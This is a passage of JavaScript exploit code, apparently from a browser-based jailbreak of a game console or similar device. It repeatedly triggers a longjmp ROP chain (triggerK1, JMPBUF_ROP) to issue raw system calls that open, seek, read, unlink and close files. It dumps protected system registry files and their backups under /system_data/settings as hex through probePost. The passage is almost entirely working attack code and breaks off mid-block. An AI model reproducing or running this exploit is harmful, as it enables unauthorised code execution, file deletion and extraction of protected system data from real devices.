probePost('p12wr-readback', `fd=0x${hex32(p12rdFd)}|rd=0x${hex32(p12rdLen)}|asc=${p12rdAsc}|k1=${k1Count}`);
p12_frame(6, p12rdFd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(10, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12unlinkRv = stage_view.getUint32(RESULT_OFF, true);
probePost('p12wr-unlink', `rv=0x${hex32(p12unlinkRv)}|k1=${k1Count}`);
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12goneFd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12wr-gone', `fd=0x${hex32(p12goneFd)}|k1=${k1Count}`);
p12fsSetPath('/system_data/settings/sysreg.000');
p12_frame(5, stage.backing + 0x13F00, 1, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sysWrFd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12sysWrFd, 0, 2); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sysSize = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12sysWrFd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sysClose = stage_view.getUint32(RESULT_OFF, true);
probePost('p12wr-sys0', `fd=0x${hex32(p12sysWrFd)}|size=0x${hex32(p12sysSize)}|close=0x${hex32(p12sysClose)}|k1=${k1Count}`);
const p12bufHex = (off, n) => { let s = ''; for (let i = 0; i < n; i++) s += stage_view.getUint8(off + i).toString(16).padStart(2, '0'); return s; };
p12fsSetPath('/system_data/settings/sysreg.000');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sysB0Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12sysB0Fd, stage.backing + 0x10000, 0xc00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sysB0Rd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12sysB0Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12sys-backup-0', `fd=0x${hex32(p12sysB0Fd)}|rd=0x${hex32(p12sysB0Rd)}|k1=${k1Count}`);
for (let p12sysI = 0; p12sysI < Math.ceil(p12sysB0Rd / 384); p12sysI++) { const p12sysN = Math.min(384, p12sysB0Rd - p12sysI * 384); probePost(`p12sys0b-${p12sysI}`, `off=${p12sysI * 384}|n=${p12sysN}|hex=${p12bufHex(0x10000 + p12sysI * 384, p12sysN)}|k1=${k1Count}`); }
p12fsSetPath('/system_data/settings/sysreg.001');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sysB1Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12sysB1Fd, stage.backing + 0x10000, 0xc00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sysB1Rd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12sysB1Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12sys-backup-1', `fd=0x${hex32(p12sysB1Fd)}|rd=0x${hex32(p12sysB1Rd)}|k1=${k1Count}`);
for (let p12sysI = 0; p12sysI < Math.ceil(p12sysB1Rd / 384); p12sysI++) { const p12sysN = Math.min(384, p12sysB1Rd - p12sysI * 384); probePost(`p12sys1b-${p12sysI}`, `off=${p12sysI * 384}|n=${p12sysN}|hex=${p12bufHex(0x10000 + p12sysI * 384, p12sysN)}|k1=${k1Count}`); }
p12fsSetPath('/system_data/settings/sysreg.002');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sysB2Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12sysB2Fd, stage.backing + 0x10000, 0xc00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sysB2Rd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12sysB2Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12sys-backup-2', `fd=0x${hex32(p12sysB2Fd)}|rd=0x${hex32(p12sysB2Rd)}|k1=${k1Count}`);
for (let p12sysI = 0; p12sysI < Math.ceil(p12sysB2Rd / 384); p12sysI++) { const p12sysN = Math.min(384, p12sysB2Rd - p12sysI * 384); probePost(`p12sys2b-${p12sysI}`, `off=${p12sysI * 384}|n=${p12sysN}|hex=${p12bufHex(0x10000 + p12sysI * 384, p12sysN)}|k1=${k1Count}`); }
p12fsSetPath('/system_data/settings/sysreg.003');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sysB3Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12sysB3Fd, stage.backing + 0x10000, 0xc00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sysB3Rd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12sysB3Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12sys-backup-3', `fd=0x${hex32(p12sysB3Fd)}|rd=0x${hex32(p12sysB3Rd)}|k1=${k1Count}`);
for (let p12sysI = 0; p12sysI < Math.ceil(p12sysB3Rd / 384); p12sysI++) { const p12sysN = Math.min(384, p12sysB3Rd - p12sysI * 384); probePost(`p12sys3b-${p12sysI}`, `off=${p12sysI * 384}|n=${p12sysN}|hex=${p12bufHex(0x10000 + p12sysI * 384, p12sysN)}|k1=${k1Count}`); }
}
if (false) {
const p12bufHex2 = (off, n) => { let s = ''; for (let i = 0; i < n; i++) s += stage_view.getUint8(off + i).toString(16).padStart(2, '0'); return s; };
p12fsSetPath('/system_data/settings/sysreg.001.bup');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12bup1Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12bup1Fd, 0, 2); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12bup1Size = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12bup1Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12bup1Fd, stage.backing + 0x10000, 0x3f00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12bup1Rd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12bup1Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12bup-full-1', `fd=0x${hex32(p12bup1Fd)}|size=0x${hex32(p12bup1Size)}|rd=0x${hex32(p12bup1Rd)}|k1=${k1Count}`);
const p12bup1Chunks = (p12bup1Rd > 0 && p12bup1Rd <= 0x3f00) ? Math.ceil(p12bup1Rd / 384) : 0;
for (let p12bupI = 0; p12bupI < p12bup1Chunks; p12bupI++) { const p12bupN = Math.min(384, p12bup1Rd - p12bupI * 384); probePost(`p12bup1b-${p12bupI}`, `off=${p12bupI * 384}|n=${p12bupN}|hex=${p12bufHex2(0x10000 + p12bupI * 384, p12bupN)}|k1=${k1Count}`); }
p12fsSetPath('/system_data/settings/sysreg.002.bup');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12bup2Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12bup2Fd, 0, 2); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12bup2Size = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12bup2Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12bup2Fd, stage.backing + 0x10000, 0x3f00); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12bup2Rd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12bup2Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12bup-full-2', `fd=0x${hex32(p12bup2Fd)}|size=0x${hex32(p12bup2Size)}|rd=0x${hex32(p12bup2Rd)}|k1=${k1Count}`);
const p12bup2Chunks = (p12bup2Rd > 0 && p12bup2Rd <= 0x3f00) ? Math.ceil(p12bup2Rd / 384) : 0;
for (let p12bupI = 0; p12bupI < p12bup2Chunks; p12bupI++) { const p12bupN = Math.min(384, p12bup2Rd - p12bupI * 384); probePost(`p12bup2b-${p12bupI}`, `off=${p12bupI * 384}|n=${p12bupN}|hex=${p12bufHex2(0x10000 + p12bupI * 384, p12bupN)}|k1=${k1Count}`); }
}
const p12bufHex2 = (off, n) => { let s = ''; for (let i = 0; i < n; i++) s += stage_view.getUint8(off + i).toString(16).padStart(2, '0'); return s; };
if (false) {
const p12sizeHex = (n) => n.toString(16);
p12fsSetPath('/system_data/settings/sysreg.000');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sz0Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12sz0Fd, 0, 2); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sz0 = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12sz0Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12sz-sys0', `fd=0x${hex32(p12sz0Fd)}|size=0x${p12sizeHex(p12sz0)}|k1=${k1Count}`);
p12fsSetPath('/system_data/settings/sysreg.001');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sz1Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12sz1Fd, 0, 2); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sz1 = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12sz1Fd, 0xc00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12sz1Fd, stage.backing + 0x10000, 0x40); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sz1Off = stage_view.getUint32(RESULT_OFF, true);
const p12sz1Hex = p12bufHex2(0x10000, 0x40);
p12_frame(6, p12sz1Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12sz-sys1', `fd=0x${hex32(p12sz1Fd)}|size=0x${p12sizeHex(p12sz1)}|offc00rd=0x${hex32(p12sz1Off)}|hexc00=${p12sz1Hex}|k1=${k1Count}`);
p12fsSetPath('/system_data/settings/sysreg.002');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sz2Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12sz2Fd, 0, 2); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sz2 = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12sz2Fd, 0xc00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12sz2Fd, stage.backing + 0x10000, 0x40); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sz2Off = stage_view.getUint32(RESULT_OFF, true);
const p12sz2Hex = p12bufHex2(0x10000, 0x40);
p12_frame(6, p12sz2Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12sz-sys2', `fd=0x${hex32(p12sz2Fd)}|size=0x${p12sizeHex(p12sz2)}|offc00rd=0x${hex32(p12sz2Off)}|hexc00=${p12sz2Hex}|k1=${k1Count}`);
p12fsSetPath('/system_data/settings/sysreg.003');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sz3Fd = stage_view.getUint32(RESULT_OFF, true);
p12_frame(478, p12sz3Fd, 0, 2); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12sz3 = stage_view.getUint32(RESULT_OFF, true);
p12_frame(6, p12sz3Fd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12sz-sys3', `fd=0x${hex32(p12sz3Fd)}|size=0x${p12sizeHex(p12sz3)}|k1=${k1Count}`);
}
if (false) {
const p12cmpEq = (a, b, n) => { for (let p12i = 0; p12i < n; p12i++) if (stage_view.getUint8(a + p12i) !== stage_view.getUint8(b + p12i)) return 0; return 1; };
const p12cmpProbe = (label, off) => { const eq = p12cmpEq(0x10000, 0x10200, 0x80); probePost(label, `off=0x${off.toString(16)}|eq=${eq}|a=${p12bufHex2(0x10000, 16)}|b=${p12bufHex2(0x10200, 16)}|k1=${k1Count}`); };
p12fsSetPath('/system_data/settings/sysreg.001');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12c1aFd = stage_view.getUint32(RESULT_OFF, true);
p12fsSetPath('/system_data/settings/sysreg.001.bup');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12c1bFd = stage_view.getUint32(RESULT_OFF, true);
{
p12_frame(478, p12c1aFd, 0x0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c1aFd, stage.backing + 0x10000, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(478, p12c1bFd, 0x0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c1bFd, stage.backing + 0x10200, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cmpProbe('p12cmp1-0', 0x0);
}
{
p12_frame(478, p12c1aFd, 0xc00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c1aFd, stage.backing + 0x10000, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(478, p12c1bFd, 0xc00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c1bFd, stage.backing + 0x10200, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cmpProbe('p12cmp1-0c00', 0xc00);
}
{
p12_frame(478, p12c1aFd, 0x1000, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c1aFd, stage.backing + 0x10000, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(478, p12c1bFd, 0x1000, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c1bFd, stage.backing + 0x10200, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cmpProbe('p12cmp1-1000', 0x1000);
}
{
p12_frame(478, p12c1aFd, 0x18000, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c1aFd, stage.backing + 0x10000, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(478, p12c1bFd, 0x18000, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c1bFd, stage.backing + 0x10200, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cmpProbe('p12cmp1-18000', 0x18000);
}
{
p12_frame(478, p12c1aFd, 0x27f00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c1aFd, stage.backing + 0x10000, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(478, p12c1bFd, 0x27f00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c1bFd, stage.backing + 0x10200, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cmpProbe('p12cmp1-27f00', 0x27f00);
}
p12_frame(6, p12c1aFd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(6, p12c1bFd, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fsSetPath('/system_data/settings/sysreg.002');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12c2aFd = stage_view.getUint32(RESULT_OFF, true);
p12fsSetPath('/system_data/settings/sysreg.002.bup');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12c2bFd = stage_view.getUint32(RESULT_OFF, true);
{
p12_frame(478, p12c2aFd, 0x0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c2aFd, stage.backing + 0x10000, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(478, p12c2bFd, 0x0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c2bFd, stage.backing + 0x10200, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cmpProbe('p12cmp2-0', 0x0);
}
{
p12_frame(478, p12c2aFd, 0xc00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c2aFd, stage.backing + 0x10000, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(478, p12c2bFd, 0xc00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c2bFd, stage.backing + 0x10200, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cmpProbe('p12cmp2-0c00', 0xc00);
}
{
p12_frame(478, p12c2aFd, 0x1000, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c2aFd, stage.backing + 0x10000, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(478, p12c2bFd, 0x1000, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c2bFd, stage.backing + 0x10200, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cmpProbe('p12cmp2-1000', 0x1000);
}
{
p12_frame(478, p12c2aFd, 0x50000, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c2aFd, stage.backing + 0x10000, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(478, p12c2bFd, 0x50000, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12c2bFd, stage.backing + 0x10200, 0x80); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cmpProbe('p12cmp2-50000', 0x50000);
}
{
